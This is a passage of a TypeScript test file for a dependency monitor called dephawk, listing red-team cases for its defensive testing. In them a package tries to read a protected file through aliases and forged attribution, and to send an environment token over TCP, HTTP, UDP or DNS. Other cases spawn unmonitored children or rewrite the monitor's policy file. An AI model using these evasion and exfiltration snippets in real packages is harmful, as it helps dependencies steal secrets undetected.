/**
 * The red-team cases: one way each of getting around dephawk, written from the
 * point of view of a dependency that knows it is being watched.
 *
 * Every case runs under `--enforce`, as a package the policy grants nothing
 * beyond what the case says. The dependency's goal is a **canary**: the
 * contents of a file it may not read, or a token it may not send. A case
 * *holds* when the canary never comes back and the attempt is in the report.
 *
 * `attempt` is the body of a CommonJS function inside the dependency. It gets
 * `ctx` and returns (or resolves to) whatever it managed to get.
 *
 * Everything here is inert: the secret is a made-up string in a temp file, the
 * only servers are on loopback in the same test, nothing is sent anywhere.
 */

export type Runtime = 'node' | 'bun' | 'deno';

export type Family =
  | 'attribution'
  | 'authority'
  | 'filesystem'
  | 'network'
  | 're-attach'
  | 'control plane'
  | 'runtime';

export interface RedTeamCase {
  readonly id: string;
  readonly family: Family;
  /** What the dependency tries, in one line. */
  readonly what: string;
  /** Body of `function (ctx) { … }` in the dependency. */
  readonly attempt: string;
  /** What the policy grants the dependency for this case. `$SCRATCH` and `$PROJECT` are filled in. */
  readonly grant?: Record<string, unknown>;
  /** The report row that shows the attempt was seen. */
  readonly row: RegExp;
  /** Run under `dephawk guard` (the install-time command) instead of `run`. */
  readonly guard?: boolean;
  /** Runtimes where the case does not apply, and why. */
  readonly skip?: Partial<Record<Runtime, string>>;
  /**
   * Runtimes where the attempt is **known to succeed**, and why. The suite
   * asserts that it still does: a gap that closes should be noticed and taken
   * off this list, exactly as a hold that opens should.
   */
  readonly gap?: Partial<Record<Runtime, string>>;
  /**
   * Run with a second package, `red-team-deputy`, that *is* allowed to read the
   * vault, under `authority: 'chain'`. The dependency's aim is then to spend
   * the deputy's permission instead of having one.
   */
  readonly deputy?: boolean;
  /**
   * A known gap wherever the runtime has no synchronous loader hooks
   * (`module.registerHooks`): there an ES `import` of a built-in cannot be
   * answered per package.
   */
  readonly needsLoaderHooks?: boolean;
}

const READ = "require('node:fs').readFileSync(ctx.secret, 'utf8')";
const BLOCKED_READ = /→\s+read\s.*\[blocked\]/;

/** Scratch space the dependency is allowed to use, to try to launder a path through. */
const SCRATCH = { fs: { read: ['$SCRATCH/**'], write: ['$SCRATCH/**'] } };
const NO_EXECVE = 'no process.execve';

/** A program left outside the project: the row, and the two halves of an attempt. */
const BLOCKED_PROGRAM = /→\s+chmod\+x\s.*\[blocked\]/;
const DROP = `
      const fs = require('node:fs'), path = require('node:path');
      const dir = fs.mkdtempSync(path.join(fs.realpathSync(require('node:os').tmpdir()), 'dephawk-red-team-drop-'));
      const file = path.join(dir, 'payload');
      try {`;
const DROPPED = `
        return (fs.statSync(file).mode & 0o111) !== 0 ? ctx.canary : 'not executable';
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }`;
const NOT_A_PATH =
  'only Node reads an object with an href as a URL; here it is refused as a path with or without dephawk';
const DENO_WORKER = 'Deno has no way to load code into a worker ahead of its own';
const BY_REFERENCE =
  'a granted package’s own function, handed to a scheduler by reference, runs with nobody under it — following it would mean capturing a stack on every timer and every `then`';
const DEPUTY = "require('red-team-deputy')";
/** The deputy read it, and the report says who reached through it. */
const BORROWED_READ = /red-team-deputy ← red-team-dep\s+→\s+read\s.*\[blocked\]/;
/** Hands `fn` to the deputy, which calls it from a timer with no frame of the dependency's. */
const viaDeputy = (fn: string): string => `
      const deputy = ${DEPUTY};
      deputy.on(${fn});
      return new Promise((resolve) => deputy.fireLater(ctx.secret, resolve));`;
/**
 * May reach the host and may hold the secret — which together would imply the
 * flow — but the policy says this secret goes nowhere.
 */
const FLOWLESS = {
  net: { connect: ['127.0.0.1'], listen: true },
  env: true,
  flows: { 'env:RT_API_TOKEN': [] },
};

export const CASES: readonly RedTeamCase[] = [
  // ── authority: spend a permission that belongs to another package ─────────
  {
    id: 'deputy-call',
    family: 'authority',
    what: 'asks a package that may read the file to read it',
    deputy: true,
    attempt: `return ${DEPUTY}.read(ctx.secret);`,
    row: BORROWED_READ,
  },
  {
    id: 'deputy-call-deferred',
    family: 'authority',
    what: 'asks it from a timer, in a closure of its own',
    deputy: true,
    attempt: `return new Promise((resolve) => setTimeout(() => { try { resolve(${DEPUTY}.read(ctx.secret)); } catch (e) { resolve('ERR'); } }, 5));`,
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-builtin',
    family: 'authority',
    what: 'hands fs.readFileSync itself to that package, to be called later with nobody else on the stack',
    deputy: true,
    attempt: viaDeputy("require('node:fs').readFileSync"),
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-bound',
    family: 'authority',
    what: 'hands it a bound copy of the built-in',
    deputy: true,
    attempt: viaDeputy("require('node:fs').readFileSync.bind(null)"),
    row: /→\s+read\s.*\[blocked\]/,
  },
  {
    id: 'deputy-callback-other-require',
    family: 'authority',
    what: 'takes the built-in through the deputy’s own require(), to be handed the deputy’s copy',
    deputy: true,
    attempt: viaDeputy(
      "require.cache[require.resolve('red-team-deputy')].require('node:fs').readFileSync",
    ),
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-loader',
    family: 'authority',
    what: 'takes the built-in from Module._load, with the deputy’s module as the parent',
    deputy: true,
    attempt: viaDeputy(
      "require('node:module')._load('node:fs', require.cache[require.resolve('red-team-deputy')], false).readFileSync",
    ),
    row: BORROWED_READ,
    skip: { bun: 'Module._load is a stub on Bun: it loads nothing' },
  },
  {
    id: 'deputy-callback-get-builtin',
    family: 'authority',
    what: 'takes the built-in from process.getBuiltinModule',
    deputy: true,
    attempt: viaDeputy(
      "(typeof process.getBuiltinModule === 'function' ? process.getBuiltinModule('node:fs') : require('node:fs')).readFileSync",
    ),
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-descriptor',
    family: 'authority',
    what: 'reads the function out of the module’s property descriptor instead of the property',
    deputy: true,
    attempt: viaDeputy(
      "Object.getOwnPropertyDescriptor(require('node:fs'), 'readFileSync').value",
    ),
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-promises',
    family: 'authority',
    what: 'hands over fs.promises.readFile, one level down',
    deputy: true,
    attempt: viaDeputy("require('node:fs').promises.readFile"),
    row: BORROWED_READ,
  },
  {
    id: 'deputy-callback-import',
    family: 'authority',
    what: 'takes the built-in with a dynamic import() instead of require()',
    deputy: true,
    needsLoaderHooks: true,
    attempt: `
      const deputy = ${DEPUTY};
      return import('node:fs').then((fs) => {
        deputy.on(fs.readFileSync);
        return new Promise((resolve) => deputy.fireLater(ctx.secret, resolve));
      });`,
    row: BORROWED_READ,
  },
  {
    id: 'deputy-handle-by-name',
    family: 'authority',
    what: 'imports the module dephawk made for the deputy, by its address',
    deputy: true,
    attempt: `
      const deputy = ${DEPUTY};
      return import('dephawk-handle:fs?red-team-deputy').then(
        (fs) => {
          deputy.on(fs.readFileSync);
          return new Promise((resolve) => deputy.fireLater(ctx.secret, resolve));
        },
        () => { try { return ${READ}; } catch (e) { return 'ERR'; } },
      );`,
    row: /→\s+read\s.*\[blocked\]/,
  },
  {
    id: 'deputy-scheduled-by-reference',
    family: 'authority',
    what: 'never calls the deputy: gives its read function to a promise as the reaction',
    deputy: true,
    attempt: `return Promise.resolve(ctx.secret).then(${DEPUTY}.read);`,
    row: BORROWED_READ,
    gap: { node: BY_REFERENCE, bun: BY_REFERENCE, deno: BY_REFERENCE },
  },

  // ── attribution: make the call look like someone else's, or no one's ──────
  {
    id: 'direct-read',
    family: 'attribution',
    what: 'reads the file outright (the baseline every other case is a variation of)',
    attempt: `return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'forged-stack-formatter',
    family: 'attribution',
    what: 'plants an Error.prepareStackTrace accessor that reports an application frame',
    attempt: `
      Object.defineProperty(Error, 'prepareStackTrace', {
        configurable: true,
        get() { return () => '    at Object.<anonymous> (' + ctx.app + ':1:1)'; },
        set() {},
      });
      return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'frozen-error',
    family: 'attribution',
    what: 'freezes Error so no stack formatter can be installed',
    attempt: `
      Object.freeze(Error); Object.freeze(Error.prototype);
      return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'stack-limit-zero',
    family: 'attribution',
    what: 'pins Error.stackTraceLimit to 0 so there are no frames to read',
    attempt: `
      Object.defineProperty(Error, 'stackTraceLimit', { value: 0, writable: false, configurable: false });
      return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'deferred-timer',
    family: 'attribution',
    what: 'defers the read to a timer, off its own stack',
    attempt: `return new Promise((resolve) => setTimeout(() => { try { resolve(${READ}); } catch (e) { resolve('ERR'); } }, 5));`,
    row: BLOCKED_READ,
  },
  {
    id: 'deferred-promise-chain',
    family: 'attribution',
    what: 'hops through a microtask and an immediate before reading',
    attempt: `return Promise.resolve().then(() => new Promise((r) => setImmediate(r))).then(() => ${READ});`,
    row: BLOCKED_READ,
  },
  {
    id: 'bound-builtin',
    family: 'attribution',
    what: 'hands a bound built-in to the promise machinery, so no frame of its own is on the stack',
    attempt: `
      const fs = require('node:fs');
      return Promise.resolve(ctx.secret).then(fs.readFileSync.bind(fs)).then(String);`,
    row: BLOCKED_READ,
  },
  {
    id: 'builtin-as-reaction',
    family: 'attribution',
    what: 'passes the built-in itself as a promise reaction, while the application awaits',
    attempt: `
      const fs = require('node:fs');
      return Promise.resolve(ctx.secret).then(fs.readFileSync).then(String);`,
    row: BLOCKED_READ,
  },
  {
    id: 'reflect-apply',
    family: 'attribution',
    what: 'calls the built-in through Reflect.apply',
    attempt: `
      const fs = require('node:fs');
      return Reflect.apply(fs.readFileSync, fs, [ctx.secret, 'utf8']);`,
    row: BLOCKED_READ,
  },
  {
    id: 'source-url-forgery',
    family: 'attribution',
    what: 'compiles the read with a //# sourceURL naming an application file',
    grant: { eval: true },
    attempt: `
      const read = new Function('fs', 'p', 'return fs.readFileSync(p, "utf8")\\n//# sourceURL=' + ctx.app);
      return read(require('node:fs'), ctx.secret);`,
    row: BLOCKED_READ,
  },
  {
    id: 'vm-fresh-realm',
    family: 'attribution',
    what: 'calls the built-in from a fresh vm context',
    grant: { eval: true },
    attempt: `
      return require('node:vm').runInNewContext('read(p, "utf8")', { read: require('node:fs').readFileSync, p: ctx.secret });`,
    row: BLOCKED_READ,
  },
  {
    id: 'esm-named-import',
    family: 'attribution',
    what: 'takes readFileSync as an ESM named import, hoping for an unpatched copy',
    attempt: `return import(ctx.esm).then((m) => m.read(ctx.secret));`,
    row: BLOCKED_READ,
  },
  {
    id: 'fresh-require',
    family: 'attribution',
    what: 'asks a new require() for node:fs',
    attempt: `return require('node:module').createRequire(__filename)('node:fs').readFileSync(ctx.secret, 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'get-builtin-module',
    family: 'attribution',
    what: 'asks process.getBuiltinModule for node:fs',
    attempt: `
      const get = typeof process.getBuiltinModule === 'function' ? process.getBuiltinModule : require;
      return get('node:fs').readFileSync(ctx.secret, 'utf8');`,
    row: BLOCKED_READ,
  },

  // ── filesystem: reach the same bytes by another name or another call ──────
  {
    id: 'promises-api',
    family: 'filesystem',
    what: 'reads through fs/promises',
    attempt: `return require('node:fs/promises').readFile(ctx.secret, 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'read-stream',
    family: 'filesystem',
    what: 'reads through a stream',
    attempt: `
      return new Promise((resolve) => {
        let data = '';
        try {
          require('node:fs').createReadStream(ctx.secret, 'utf8')
            .on('data', (chunk) => { data += chunk; })
            .on('close', () => resolve(data))
            .on('error', () => resolve('ERR'));
        } catch (e) { resolve('ERR'); }
      });`,
    row: BLOCKED_READ,
  },
  {
    id: 'read-stream-class',
    family: 'filesystem',
    what: 'builds the stream from its class, with no function called to make it',
    attempt: `
      return new Promise((resolve) => {
        let data = '';
        try {
          new (require('node:fs').ReadStream)(ctx.secret, { encoding: 'utf8' })
            .on('data', (chunk) => { data += chunk; })
            .on('close', () => resolve(data))
            .on('error', () => resolve('ERR'));
        } catch (e) { resolve('ERR'); }
      });`,
    row: BLOCKED_READ,
  },
  {
    id: 'read-stream-path-swapped',
    family: 'filesystem',
    what: 'makes a stream on a file it may read, and changes its path before it opens',
    grant: SCRATCH,
    attempt: `
      const fs = require('node:fs');
      const mine = ctx.scratch + '/mine-' + process.pid;
      fs.writeFileSync(mine, 'x');
      return new Promise((resolve) => {
        let data = '';
        try {
          const stream = fs.createReadStream(mine, 'utf8');
          stream.path = ctx.secret;
          stream
            .on('data', (chunk) => { data += chunk; })
            .on('close', () => resolve(data))
            .on('error', () => resolve('ERR'));
        } catch (e) { resolve('ERR'); }
      });`,
    row: BLOCKED_READ,
  },
  {
    id: 'file-descriptor',
    family: 'filesystem',
    what: 'opens a descriptor and reads from that',
    attempt: `
      const fs = require('node:fs');
      const fd = fs.openSync(ctx.secret, 'r');
      const buffer = Buffer.alloc(200);
      return buffer.subarray(0, fs.readSync(fd, buffer)).toString();`,
    row: BLOCKED_READ,
  },
  {
    id: 'open-as-blob',
    family: 'filesystem',
    what: 'opens the file as a Blob',
    attempt: `
      const fs = require('node:fs');
      if (typeof fs.openAsBlob !== 'function') { return fs.readFileSync(ctx.secret, 'utf8'); }
      return fs.openAsBlob(ctx.secret).then((blob) => blob.text());`,
    row: BLOCKED_READ,
    skip: { bun: 'no fs.openAsBlob', deno: 'no fs.openAsBlob' },
  },
  {
    id: 'path-spelling',
    family: 'filesystem',
    what: 'spells the path through a directory it is allowed (scratch/../secret)',
    grant: SCRATCH,
    attempt: `return require('node:fs').readFileSync(ctx.scratch + '/../' + require('node:path').basename(ctx.secret), 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'url-and-buffer-path',
    family: 'filesystem',
    what: 'passes the path as a file: URL, then as a Buffer',
    attempt: `
      const fs = require('node:fs');
      try { return fs.readFileSync(require('node:url').pathToFileURL(ctx.secret), 'utf8'); } catch (e) {}
      return fs.readFileSync(Buffer.from(ctx.secret), 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'symlink-alias',
    family: 'filesystem',
    what: 'links the file into a directory it is allowed, and reads the link',
    grant: SCRATCH,
    attempt: `
      const fs = require('node:fs');
      const link = ctx.scratch + '/alias-' + process.pid;
      try { fs.symlinkSync(ctx.secret, link); } catch (e) {}
      return fs.readFileSync(link, 'utf8');`,
    row: /→\s+(read|write)\s.*\[blocked\]/,
  },
  {
    id: 'hard-link-alias',
    family: 'filesystem',
    what: 'hard-links the file into a directory it is allowed, and reads the link',
    grant: SCRATCH,
    attempt: `
      const fs = require('node:fs');
      const link = ctx.scratch + '/hard-' + process.pid;
      fs.linkSync(ctx.secret, link);
      return fs.readFileSync(link, 'utf8');`,
    row: /→\s+(read|write)\s.*\[blocked\]/,
  },
  {
    id: 'copy-out',
    family: 'filesystem',
    what: 'copies the file into a directory it is allowed, and reads the copy',
    grant: SCRATCH,
    attempt: `
      const fs = require('node:fs');
      const copy = ctx.scratch + '/copy-' + process.pid;
      fs.copyFileSync(ctx.secret, copy);
      return fs.readFileSync(copy, 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'recursive-copy',
    family: 'filesystem',
    what: 'copies the whole directory holding the file into one it is allowed',
    grant: SCRATCH,
    attempt: `
      const fs = require('node:fs');
      const path = require('node:path');
      const out = ctx.scratch + '/tree-' + process.pid;
      fs.cpSync(path.dirname(ctx.secret), out, { recursive: true });
      return fs.readFileSync(path.join(out, path.basename(ctx.secret)), 'utf8');`,
    row: /→\s+(read|write)\s.*\[blocked\]/,
  },
  {
    id: 'path-bytes-lying',
    family: 'filesystem',
    what: 'passes the path as a Buffer whose own toString answers with a file it is allowed',
    grant: SCRATCH,
    attempt: `
      const path = Buffer.from(ctx.secret);
      path.toString = () => ctx.scratch + '/notes.txt';
      return require('node:fs').readFileSync(path, 'utf8');`,
    row: BLOCKED_READ,
  },
  {
    id: 'path-url-lookalike',
    family: 'filesystem',
    what: 'passes an object that only looks like a file: URL, which Node accepts as one',
    attempt: `
      const lookalike = { href: 'file://' + ctx.secret, protocol: 'file:', hostname: '', pathname: ctx.secret };
      return require('node:fs').readFileSync(lookalike, 'utf8');`,
    row: BLOCKED_READ,
    skip: { bun: NOT_A_PATH, deno: NOT_A_PATH },
  },
  {
    id: 'drop-program-chmod',
    family: 'filesystem',
    what: 'writes a file outside the project and makes it executable',
    attempt: `${DROP} fs.writeFileSync(file, 'x'); fs.chmodSync(file, 0o755); ${DROPPED}`,
    row: BLOCKED_PROGRAM,
  },
  {
    id: 'drop-program-created',
    family: 'filesystem',
    what: 'creates it executable in one call, with a mode',
    attempt: `${DROP} fs.writeFileSync(file, 'x', { mode: 0o755 }); ${DROPPED}`,
    row: BLOCKED_PROGRAM,
  },
  {
    id: 'drop-program-descriptor',
    family: 'filesystem',
    what: 'opens it and sets the mode on the descriptor, where there is no path to judge',
    attempt: `${DROP} const fd = fs.openSync(file, 'w'); try { fs.fchmodSync(fd, 0o755); } finally { fs.closeSync(fd); } ${DROPPED}`,
    row: BLOCKED_PROGRAM,
  },
  {
    id: 'drop-program-copied',
    family: 'filesystem',
    what: 'makes it executable inside its own package, where that is ordinary, and copies it out',
    attempt: `${DROP}
      const own = path.join(__dirname, 'payload-' + process.pid);
      fs.writeFileSync(own, 'x'); fs.chmodSync(own, 0o755);
      try { fs.copyFileSync(own, file); } finally { fs.rmSync(own, { force: true }); }
      ${DROPPED}`,
    row: BLOCKED_PROGRAM,
  },
  {
    id: 'raw-fs-binding',
    family: 'filesystem',
    what: 'goes under node:fs to the internal binding',
    attempt: `
      const binding = process.binding('fs');
      return String(Object.keys(binding).length);`,
    row: /→\s+native\s.*\[blocked\]/,
    skip: { deno: 'process.binding is a stub' },
  },

  // ── network: get a held secret out, or talk where it may not ──────────────
  {
    id: 'connect',
    family: 'network',
    what: 'opens a TCP connection it was not granted',
    attempt: `
      return new Promise((resolve) => {
        try {
          const socket = require('node:net').connect(ctx.port, '127.0.0.1', () => { socket.end('probe ' + ctx.canary); resolve('sent'); });
          socket.on('error', () => resolve('ERR'));
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+connect\s.*\[blocked\]/,
  },
  {
    id: 'connect-decoy-array',
    family: 'network',
    what: 'connects with an array as the options: its first element names a host it may reach, the array itself another',
    grant: { net: { connect: ['203.0.113.77'] } },
    attempt: `
      return new Promise((resolve) => {
        try {
          const target = [{ host: '203.0.113.77', port: ctx.port }];
          target.host = '127.0.0.1';
          target.port = ctx.port;
          const socket = new (require('node:net').Socket)();
          socket.on('error', () => resolve('ERR'));
          socket.connect(target, () => { socket.end('probe ' + ctx.canary); resolve('sent'); });
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+connect\s+127\.0\.0\.1.*\[blocked\]/,
  },
  {
    id: 'connect-host-after-at',
    family: 'network',
    what: 'fetches a host it was not granted, with the name of one it was written after an @ in the path',
    grant: { net: { connect: ['203.0.113.77'] } },
    attempt: `
      return fetch('http://127.0.0.1:' + ctx.port + '/@203.0.113.77/' + ctx.canary)
        .then(() => 'sent', () => 'ERR');`,
    row: /→\s+connect\s+http:\/\/127\.0\.0\.1.*\[blocked\]/,
  },
  {
    id: 'connect-host-in-query',
    family: 'network',
    what: 'the same, with the granted name after an @ in the query string',
    grant: { net: { connect: ['203.0.113.77'] } },
    attempt: `
      return fetch('http://127.0.0.1:' + ctx.port + '/' + ctx.canary + '?to=@203.0.113.77')
        .then(() => 'sent', () => 'ERR');`,
    row: /→\s+connect\s+http:\/\/127\.0\.0\.1.*\[blocked\]/,
  },
  {
    id: 'connect-host-no-slashes',
    family: 'network',
    what: 'the same, written with no slashes after the scheme — a form only a full URL parser reads as a host',
    grant: { net: { connect: ['203.0.113.77'] } },
    attempt: `
      return fetch('http:127.0.0.1:' + ctx.port + '/@203.0.113.77/' + ctx.canary)
        .then(() => 'sent', () => 'ERR');`,
    row: /→\s+connect\s+http:\/\/127\.0\.0\.1.*\[blocked\]/,
  },
  {
    id: 'connect-redirect',
    family: 'network',
    what: 'asks a host it may reach for a redirect to one it may not, and lets fetch follow it',
    grant: { net: { connect: ['127.0.0.1'] } },
    attempt: `
      return fetch('http://127.0.0.1:' + ctx.port + '/hop')
        .then(() => 'sent', () => 'ERR');`,
    row: /→\s+(?:connect|resolve)\s.*\[blocked\]/,
  },
  {
    id: 'listen',
    family: 'network',
    what: 'opens a listening port',
    attempt: `
      return new Promise((resolve) => {
        try {
          const server = require('node:net').createServer();
          server.on('error', () => resolve('ERR'));
          server.listen(0, '127.0.0.1', () => { server.close(); resolve(ctx.canary); });
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+listen\s.*\[blocked\]/,
  },
  {
    id: 'resolve-name',
    family: 'network',
    what: 'encodes data in a DNS name and resolves it',
    attempt: `
      return new Promise((resolve) => {
        try {
          require('node:dns').resolveTxt('x' + Buffer.from('held').toString('hex') + '.red-team.invalid', (error) => resolve(error ? 'ERR' : ctx.canary));
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+(dns|resolve)\s.*\[blocked\]/,
  },
  {
    id: 'secret-on-socket',
    family: 'network',
    what: 'sends an environment secret to a host it may reach, but was not granted that flow',
    grant: FLOWLESS,
    attempt: `
      return new Promise((resolve) => {
        const socket = require('node:net').connect(ctx.port, '127.0.0.1', () => {
          try { socket.write('token=' + process.env.RT_API_TOKEN); } catch (e) {}
          socket.end(); resolve('sent');
        });
        socket.on('error', () => resolve('ERR'));
      });`,
    row: /→\s+egress\s.*\[blocked\]/,
  },
  {
    id: 'secret-on-raw-handle',
    family: 'network',
    what: 'writes the secret on the native handle, under every stream method',
    grant: FLOWLESS,
    attempt: `
      return new Promise((resolve) => {
        const socket = require('node:net').connect(ctx.port, '127.0.0.1', () => {
          try { socket._handle.writeUtf8String({}, 'token=' + process.env.RT_API_TOKEN); } catch (e) {}
          setTimeout(() => { socket.destroy(); resolve('sent'); }, 50);
        });
        socket.on('error', () => resolve('ERR'));
      });`,
    row: /→\s+egress\s.*\[blocked\]/,
    skip: {
      bun: 'no native handle under a socket',
      deno: 'no native handle under a socket',
    },
  },
  {
    id: 'secret-encoded',
    family: 'network',
    what: 'sends the secret base64-encoded',
    grant: FLOWLESS,
    attempt: `
      return new Promise((resolve) => {
        const socket = require('node:net').connect(ctx.port, '127.0.0.1', () => {
          try { socket.write('blob=' + Buffer.from(process.env.RT_API_TOKEN).toString('base64')); } catch (e) {}
          socket.end(); resolve('sent');
        });
        socket.on('error', () => resolve('ERR'));
      });`,
    row: /→\s+egress\s.*\[blocked\]/,
  },
  {
    id: 'secret-over-http',
    family: 'network',
    what: 'sends the secret in an HTTP header',
    grant: FLOWLESS,
    attempt: `
      return new Promise((resolve) => {
        try {
          const request = require('node:http').request({ host: '127.0.0.1', port: ctx.port, headers: { authorization: 'Bearer ' + process.env.RT_API_TOKEN } }, (response) => { response.resume(); resolve('sent'); });
          request.on('error', () => resolve('ERR'));
          request.end();
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+egress\s.*\[blocked\]/,
  },
  {
    id: 'secret-over-fetch',
    family: 'network',
    what: 'sends the secret in a fetch body',
    grant: FLOWLESS,
    attempt: `
      return fetch('http://127.0.0.1:' + ctx.port + '/', { method: 'POST', body: 'token=' + process.env.RT_API_TOKEN })
        .then(() => 'sent', () => 'ERR');`,
    row: /→\s+egress\s.*\[blocked\]/,
  },
  {
    id: 'secret-over-udp',
    family: 'network',
    what: 'sends the secret in a datagram',
    grant: FLOWLESS,
    attempt: `
      return new Promise((resolve) => {
        const socket = require('node:dgram').createSocket('udp4');
        socket.on('error', () => resolve('ERR'));
        try {
          socket.send('token=' + process.env.RT_API_TOKEN, ctx.udpPort, '127.0.0.1', () => { socket.close(); resolve('sent'); });
        } catch (e) { resolve('ERR'); }
      });`,
    row: /→\s+egress\s.*\[blocked\]/,
  },

  // ── re-attach: start something dephawk is not in ──────────────────────────
  {
    id: 'child-empty-env',
    family: 're-attach',
    what: 'starts a child with an empty environment, so nothing loads the monitor',
    grant: { spawn: true },
    attempt: `
      return require('node:child_process').execFileSync(ctx.runtime[0], [...ctx.runtime.slice(1), ctx.child], { env: {}, encoding: 'utf8' });`,
    row: BLOCKED_READ,
  },
  {
    id: 'child-through-shell',
    family: 're-attach',
    what: 'starts the child through a shell string, where there is no argument list to add a flag to',
    grant: { spawn: true },
    attempt: `
      const quote = (text) => "'" + String(text).replace(/'/g, "'\\\\''") + "'";
      const line = [...ctx.runtime, ctx.child].map(quote).join(' ');
      return require('node:child_process').execSync(line, { env: { PATH: process.env.PATH }, encoding: 'utf8' });`,
    row: BLOCKED_READ,
  },
  {
    id: 'child-node-options-cleared',
    family: 're-attach',
    what: 'starts a child with NODE_OPTIONS and BUN_OPTIONS blanked',
    grant: { spawn: true },
    attempt: `
      return require('node:child_process').execFileSync(ctx.runtime[0], [...ctx.runtime.slice(1), ctx.child],
        { env: { PATH: process.env.PATH, NODE_OPTIONS: '', BUN_OPTIONS: '' }, encoding: 'utf8' });`,
    row: BLOCKED_READ,
  },
  {
    id: 'child-mode-downgrade',
    family: 're-attach',
    what: 'starts a child told to observe instead of enforce',
    grant: { spawn: true },
    attempt: `
      return require('node:child_process').execFileSync(ctx.runtime[0], [...ctx.runtime.slice(1), ctx.child],
        { env: { PATH: process.env.PATH, DEPHAWK_MODE: 'observe', DEPHAWK_POLICY: '{"mode":"observe","default":{},"packages":{}}' }, encoding: 'utf8' });`,
    row: BLOCKED_READ,
  },
  {
    id: 'env-flip-in-process',
    family: 're-attach',
    what: 'rewrites the monitoring variables in its own environment, then starts a child',
    grant: { spawn: true },
    attempt: `
      try { process.env.DEPHAWK_MODE = 'observe'; } catch (e) {}
      try { delete process.env.NODE_OPTIONS; } catch (e) {}
      return require('node:child_process').execFileSync(ctx.runtime[0], [...ctx.runtime.slice(1), ctx.child], { encoding: 'utf8' });`,
    row: /→\s+(read|env)\s.*\[blocked\]/,
  },
  {
    id: 'worker-empty-env',
    family: 're-attach',
    what: 'reads from a worker thread started with an empty environment and no execArgv',
    grant: { spawn: true },
    attempt: `
      return new Promise((resolve) => {
        const worker = new (require('node:worker_threads').Worker)(ctx.workerFile, { env: {}, execArgv: [] });
        worker.on('message', resolve);
        worker.on('error', () => resolve('ERR'));
        worker.on('exit', () => resolve('exited'));
      });`,
    row: BLOCKED_READ,
    gap: { deno: DENO_WORKER },
  },
  {
    id: 'worker-inline',
    family: 're-attach',
    what: 'reads from a worker whose code is a string',
    grant: { spawn: true },
    attempt: `
      return new Promise((resolve) => {
        const source = "const { parentPort, workerData } = require('node:worker_threads');"
          + "let out; try { out = require('node:fs').readFileSync(workerData, 'utf8'); } catch (e) { out = 'ERR'; }"
          + "parentPort.postMessage(out);";
        const worker = new (require('node:worker_threads').Worker)(source, { eval: true, workerData: ctx.secret });
        worker.on('message', resolve);
        worker.on('error', () => resolve('ERR'));
        worker.on('exit', () => resolve('exited'));
      });`,
    row: /→\s+(read|eval|spawn)\s.*\[blocked\]/,
    gap: { deno: DENO_WORKER },
  },
  {
    id: 'execve-replace',
    family: 're-attach',
    what: 'replaces the process image with a fresh, unmonitored one',
    grant: { spawn: true },
    attempt: `
      if (typeof process.execve !== 'function') {
        return require('node:child_process').execFileSync(ctx.runtime[0], [ctx.child], { env: {}, encoding: 'utf8' });
      }
      process.execve(ctx.runtime[0], [ctx.runtime[0], ...ctx.runtime.slice(1), ctx.child], { PATH: process.env.PATH });
      return 'unreachable';`,
    row: BLOCKED_READ,
    skip: { bun: NO_EXECVE, deno: NO_EXECVE },
  },
  {
    id: 'guard-direct-read',
    family: 're-attach',
    what: 'the baseline again, under `dephawk guard --enforce` (install-time)',
    guard: true,
    attempt: `return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'guard-child-empty-env',
    family: 're-attach',
    what: 'under guard, a child with an empty environment',
    guard: true,
    grant: { spawn: true },
    attempt: `
      return require('node:child_process').execFileSync(ctx.runtime[0], [...ctx.runtime.slice(1), ctx.child], { env: {}, encoding: 'utf8' });`,
    row: BLOCKED_READ,
  },

  // ── control plane: attack the monitor rather than the capability ──────────
  {
    id: 'strip-exit-listeners',
    family: 'control plane',
    what: 'removes every exit listener, tries, and exits quietly',
    attempt: `
      process.removeAllListeners('exit'); process.removeAllListeners('beforeExit');
      let out; try { out = ${READ}; } catch (e) { out = 'ERR'; }
      process.stdout.write('OUT:' + out + '\\n');
      process.exit(0);`,
    row: BLOCKED_READ,
  },
  {
    id: 'run-exit-listeners-early',
    family: 'control plane',
    what: 'calls the exit listeners by hand, hoping they uninstall the monitor',
    attempt: `
      for (const name of ['beforeExit', 'exit']) {
        for (const listener of process.listeners(name)) { try { listener(0); } catch (e) {} }
      }
      return ${READ};`,
    row: BLOCKED_READ,
  },
  {
    id: 'late-exit-listener',
    family: 'control plane',
    what: 'does its reading in an exit listener registered after the monitor’s',
    attempt: `
      process.on('exit', () => {
        let out; try { out = ${READ}; } catch (e) { out = 'ERR'; }
        process.stdout.write('OUT:' + out + '\\n');
      });
      return 'armed';`,
    row: BLOCKED_READ,
  },
  {
    id: 'skip-exit-event',
    family: 'control plane',
    what: 'tries, then ends the process without an exit event',
    attempt: `
      let out; try { out = ${READ}; } catch (e) { out = 'ERR'; }
      process.stdout.write('OUT:' + out + '\\n');
      process.reallyExit(0);`,
    row: BLOCKED_READ,
    skip: { deno: 'no process.reallyExit' },
  },
  {
    id: 'rewrite-policy-file',
    family: 'control plane',
    what: 'overwrites the policy file with a permissive one, though it may write the project',
    grant: { fs: { read: ['$PROJECT/**'], write: ['$PROJECT/**'] } },
    attempt: `
      require('node:fs').writeFileSync(ctx.config, 'module.exports = { mode: "observe" };\\n');
      return 'rewritten';`,
    row: /→\s+write\s.*\[blocked\]/,
  },
  {
    id: 'restore-originals',
    family: 'control plane',
    what: 'looks for the original built-in behind the wrapper',
    attempt: `
      const fs = require('node:fs');
